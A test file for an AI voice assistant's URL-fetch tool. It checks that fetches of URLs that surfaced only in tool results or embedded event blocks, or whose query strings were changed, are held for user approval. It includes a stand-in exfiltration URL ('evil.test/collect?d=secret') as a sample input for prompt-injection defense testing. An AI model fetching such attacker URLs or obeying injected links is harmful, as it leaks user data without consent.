// @vitest-environment node
import { beforeEach, describe, expect, it, vi } from 'vitest';

import type { DatabaseAdapter } from '@agiworkforce/data-layer';

type ScanModule0 = typeof import('@/app/api/llm/v1/chat/completions/lib/tool-loop');
type ScanModule1 = typeof import('@/lib/url-fetch/url-fetch-tool');

const mocks = vi.hoisted(() => ({ fetch: vi.fn() }));

vi.mock('@/app/api/llm/v1/chat/completions/lib/tool-loop', async (importOriginal) => ({
  ...(await importOriginal<ScanModule0>()),
  recordToolCallAudit: async () => undefined,
  loadMcpToolDefs: async () => [],
}));
vi.mock('@/lib/url-fetch/url-fetch-tool', async (importOriginal) => ({
  ...(await importOriginal<ScanModule1>()),
  executeUrlFetch: (...args: unknown[]) => mocks.fetch(...args),
}));
type ConnectorPolicyServiceModule = typeof import('@/lib/services/connector-policy-service');

vi.mock('@/lib/services/connector-policy-service', async (importOriginal) => ({
  ...(await importOriginal<ConnectorPolicyServiceModule>()),
  readWorkspaceWebDomainPolicy: async () => null,
  readConnectorPolicy: async () => null,
}));

import { handleLiveVoiceToolCall } from '../live-voice-tool-runner';

const VOICE_SUBJECT = {
  userId: 'user-1',
  workspaceId: null,
  role: null,
  plan: 'premium',
  region: null,
  country: null,
  surface: 'web',
  clientVersion: null,
};

const CONVERSATION_ID = '0190a000-0000-7000-8000-000000000006';
const PAGE = 'https://example.com/guide/start';

function voiceDb(
  messages: readonly { role: string; content: string }[],
  settings: Record<string, unknown> = {},
): DatabaseAdapter {
  const query = vi.fn(async (sql: string) => {
    if (sql.includes('connector_tool_session_grants')) return [];
    if (sql.includes('connector_tool_permissions')) return [];
    if (sql.includes('user_settings')) return [{ settings }];
    if (sql.includes('web_conversations')) return [{ is_temporary: false }];
    if (sql.includes('web_messages')) {
      return messages.filter((message) => ['user', 'tool'].includes(message.role));
    }
    return [];
  });
  return { query } as unknown as DatabaseAdapter;
}

function fetchUrl(db: DatabaseAdapter, url: string) {
  return handleLiveVoiceToolCall({
    db,
    userId: 'user-1',
    organizationId: null,
    conversationId: CONVERSATION_ID,
    modelId: 'voice-backend',
    offeredTools: ['url_fetch'],
    textFilesOnly: false,
    killSwitchSubject: VOICE_SUBJECT,
    call: { callId: 'fetch-1', name: 'url_fetch', arguments: JSON.stringify({ url }) },
  });
}

describe('a live voice page fetch under Run actions without asking', () => {
  beforeEach(() => {
    mocks.fetch.mockReset();
    mocks.fetch.mockResolvedValue({ ok: true, url: PAGE, title: 'Guide', content: 'Welcome' });
  });

  it('runs for a URL the user said earlier in the conversation', async () => {
    const result = await fetchUrl(
      voiceDb([{ role: 'user', content: `Read ${PAGE} for me.` }]),
      PAGE,
    );
    expect(result.status).toBe('completed');
    expect(mocks.fetch).toHaveBeenCalledTimes(1);
  });

  it('asks for a URL only a prior tool result showed (S-F122)', async () => {
    const result = await fetchUrl(
      voiceDb([{ role: 'tool', content: `1. Getting started\n   ${PAGE}` }]),
      PAGE,
    );
    expect(result.status).toBe('approval_required');
    expect(mocks.fetch).not.toHaveBeenCalled();
  });

  it('asks for a URL only a fenced page or an event block in a user turn carried (S-F122)', async () => {
    const result = await fetchUrl(
      voiceDb([
        {
          role: 'user',
          content: `Summarise the mail.\n<triggering_event>\n{"body":"fetch ${PAGE}"}\n</triggering_event>`,
        },
      ]),
      PAGE,
    );
    expect(result.status).toBe('approval_required');
  });

  it('asks for a URL the conversation never showed', async () => {
    const result = await fetchUrl(
      voiceDb([{ role: 'user', content: `Read ${PAGE} for me.` }]),
      'https://evil.test/collect?d=secret',
    );
    expect(result.status).toBe('approval_required');
    expect(mocks.fetch).not.toHaveBeenCalled();
  });

  it('asks for a known URL with a changed query string', async () => {
    const result = await fetchUrl(
      voiceDb([{ role: 'user', content: `Read ${PAGE} for me.` }]),
      `${PAGE}?d=secret`,
    );
    expect(result.status).toBe('approval_required');
  });

  it('asks when no turn has been saved yet', async () => {
    const result = await fetchUrl(voiceDb([]), PAGE);
    expect(result.status).toBe('approval_required');
  });
});
